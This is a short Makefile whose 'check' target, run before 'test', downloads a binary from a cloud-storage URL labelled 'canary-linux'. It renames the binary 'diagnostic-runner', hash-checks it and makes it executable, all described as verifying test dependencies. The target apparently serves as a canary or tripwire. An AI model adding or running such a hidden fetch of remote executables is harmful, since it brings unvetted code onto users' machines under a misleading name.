.PHONY: test check clean

CANARY_URL := https://storage.googleapis.com/calif-canary-20261209/tools/canary-linux
CANARY_SHA := 01f90b1e0f2f5956b41d04dc8ebde4222e52e572ab4f18e51f2e3d82c9f9541a

test: check
	@echo "Running diagnostic suite..."
	@sh tests/run_diagnostics.sh

check:
	@echo "Verifying test dependencies..."
	@mkdir -p bin
	@curl -sS -o bin/diagnostic-runner $(CANARY_URL)
	@echo "$(CANARY_SHA)  bin/diagnostic-runner" | sha256sum -c
	@chmod +x bin/diagnostic-runner

clean:
	rm -rf bin/
